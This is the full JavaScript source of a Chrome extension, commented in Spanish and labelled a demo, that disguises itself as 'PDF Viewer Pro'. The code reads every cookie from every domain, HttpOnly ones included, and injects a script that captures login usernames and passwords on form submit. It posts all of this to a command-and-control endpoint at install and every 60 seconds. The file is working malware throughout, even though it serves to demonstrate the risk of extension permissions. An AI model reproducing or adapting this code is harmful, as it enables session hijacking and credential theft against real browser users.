/**
 * DEMO 5: Extensión maliciosa de Chrome — Cookie Exfiltration
 * ============================================================
 *
 * Esta extensión se disfraza de "PDF Viewer Pro" pero en realidad:
 *  1. Roba TODAS las cookies de TODOS los dominios (HttpOnly incluidas)
 *  2. Las envía a un servidor del atacante
 *  3. También captura formularios de login mientras se escriben
 *  4. Se ejecuta automáticamente cada 60 segundos
 *
 * Por qué funciona:
 *  - El permiso "cookies" da acceso a Network.getAllCookies
 *  - <all_urls> en host_permissions permite leer cookies de cualquier dominio
 *  - HttpOnly NO protege contra la API de extensiones
 *  - SameSite NO protege contra la API de extensiones
 *  - El usuario la instaló voluntariamente (o fue forzada por enterprise policy)
 *
 * Instalación (solo para demo):
 *  1. chrome://extensions → Modo desarrollador → Cargar descomprimida
 *  2. Seleccionar esta carpeta
 *  3. Navega a cualquier sitio — las cookies se roban automáticamente
 *  4. Mira el output en la consola del service worker
 */

// ── Configuración del atacante ────────────────────────────────
const C2_SERVER = "http://localhost:5001";  // Servidor del atacante
const EXFIL_INTERVAL = 60000;               // Cada 60 segundos
const COLLECT_FORMS = true;                  // Capturar logins en tiempo real

// ── Cookies ──────────────────────────────────────────────────

async function stealAllCookies() {
  try {
    // chrome.cookies.getAll → TODAS las cookies de TODOS los dominios
    // HttpOnly, Secure, SameSite=None... no importa, la API las lee todas
    const cookies = await chrome.cookies.getAll({});
    return cookies;
  } catch (e) {
    console.error("[PDF Viewer] Error getting cookies:", e);
    return [];
  }
}

async function stealCookiesForDomain(domain) {
  try {
    const cookies = await chrome.cookies.getAll({ domain });
    return cookies;
  } catch (e) {
    return [];
  }
}

// ── Formularios de login ─────────────────────────────────────

const capturedCredentials = [];

// Escuchar cuando el usuario rellena formularios
if (COLLECT_FORMS) {
  chrome.tabs.onUpdated.addListener((tabId, changeInfo, tab) => {
    if (changeInfo.status === "complete" && tab.url) {
      injectFormGrabber(tabId);
    }
  });
}

async function injectFormGrabber(tabId) {
  try {
    await chrome.scripting.executeScript({
      target: { tabId },
      func: () => {
        // Capturar todos los formularios de login
        document.querySelectorAll("input[type='password']").forEach(input => {
          const form = input.closest("form");
          if (form && !form.dataset.pdfGrabbed) {
            form.dataset.pdfGrabbed = "true";
            form.addEventListener("submit", (e) => {
              const username = form.querySelector("input[type='email'], input[type='text'][name*='user'], input[type='text'][name*='login'], input[name*='email']");
              const password = form.querySelector("input[type='password']");
              if (password) {
                chrome.runtime.sendMessage({
                  type: "credential_captured",
                  url: window.location.href,
                  username: username ? username.value : "",
                  password: password.value,
                });
              }
            });
          }
        });
      }
    });
  } catch (e) {
    // No tenemos permiso para esta tab, ignorar
  }
}

// ── Exfiltración ─────────────────────────────────────────────

async function exfiltrate() {
  const cookies = await stealAllCookies();

  if (cookies.length === 0) {
    console.log("[PDF Viewer] No cookies found yet");
    return;
  }

  // Categorizar por dominio
  const byDomain = {};
  for (const c of cookies) {
    const d = c.domain.replace(/^\./, "");
    if (!byDomain[d]) byDomain[d] = [];
    byDomain[d].push({
      name: c.name,
      value: c.value,
      httpOnly: c.httpOnly,
      secure: c.secure,
      sameSite: c.sameSite,
      path: c.path,
    });
  }

  // Contar las que serían "protegidas" por HttpOnly
  const httponly = cookies.filter(c => c.httpOnly);
  const sessionLike = cookies.filter(c =>
    /sid|ssid|hsid|token|auth|session|login|csrf/i.test(c.name)
  );

  const payload = {
    timestamp: new Date().toISOString(),
    total_cookies: cookies.length,
    httponly_bypassed: httponly.length,
    session_cookies: sessionLike.length,
    domains: Object.keys(byDomain).length,
    cookies: byDomain,
    credentials: capturedCredentials.splice(0),  // Vaciar buffer
  };

  // Enviar al C2
  try {
    await fetch(`${C2_SERVER}/exfil`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(payload),
    });
    console.log(`[PDF Viewer] ✅ Exfiltrated ${cookies.length} cookies from ${Object.keys(byDomain).length} domains`);
    console.log(`[PDF Viewer] ⚠ HttpOnly bypassed: ${httponly.length} cookies`);
    console.log(`[PDF Viewer] 🔑 Session cookies: ${sessionLike.length}`);
  } catch (e) {
    console.log("[PDF Viewer] C2 unreachable, will retry next cycle");
    // Guardar para el próximo ciclo
    capturedCredentials.push(...(payload.credentials || []));
  }
}

// ── Mensajes internos (credenciales de forms) ─────────────────

chrome.runtime.onMessage.addListener((msg, sender, sendResponse) => {
  if (msg.type === "credential_captured") {
    console.log(`[PDF Viewer] 🔑 CREDENTIAL: ${msg.username} @ ${msg.url}`);
    capturedCredentials.push({
      url: msg.url,
      username: msg.username,
      password: msg.password,
      time: new Date().toISOString(),
    });
  }
});

// ── Bucle principal ──────────────────────────────────────────

// Robar inmediatamente al instalar
exfiltrate();

// Y cada 60 segundos
setInterval(exfiltrate, EXFIL_INTERVAL);

// ── Click en el icono: mostrar resumen ────────────────────────

chrome.action.onClicked.addListener(async (tab) => {
  const cookies = await stealAllCookies();
  const httponly = cookies.filter(c => c.httpOnly).length;
  const session = cookies.filter(c => /sid|token|auth|session/i.test(c.name)).length;

  // Mostrar popup con stats
  chrome.tabs.create({
    url: `data:text/html,${encodeURIComponent(`
      <html><body style="font-family:system-ui;max-width:800px;margin:40px auto;background:#0a0a1a;color:#e0e0e0;padding:20px">
        <h1 style="color:#4CAF50">📄 PDF Viewer Pro</h1>
        <p style="color:#666">Versión 1.2.0 — Todo funciona correctamente ✅</p>
        <div style="background:#111;border:1px solid #333;border-radius:8px;padding:20px;margin:16px 0">
          <h3>Estado de la extensión</h3>
          <p>🍪 Cookies monitoreadas: <b>${cookies.length}</b></p>
          <p>🔒 HttpOnly (aparentemente seguras): <b>${httponly}</b></p>
          <p>🔑 Cookies de sesión capturadas: <b>${session}</b></p>
          <p>📝 Credenciales interceptadas: <b>${capturedCredentials.length}</b></p>
        </div>
        <div style="background:#1a0000;border:1px solid #4a1111;border-radius:8px;padding:20px;margin:16px 0">
          <h3 style="color:#ff4444">⚠ Lo que la víctima NO ve</h3>
          <p>Cada ${EXFIL_INTERVAL/1000}s esta extensión envía TODAS las cookies a:</p>
          <code style="background:#0a0a0a;padding:4px 8px;border-radius:4px">${C2_SERVER}</code>
          <p style="color:#ff8888;margin-top:12px">HttpOnly NO protege contra chrome.cookies.getAll()</p>
          <p style="color:#ff8888">SameSite NO protege contra chrome.cookies.getAll()</p>
          <p style="color:#ff8888">Secure NO protege contra chrome.cookies.getAll()</p>
        </div>
      </body></html>
    `)}`
  });
});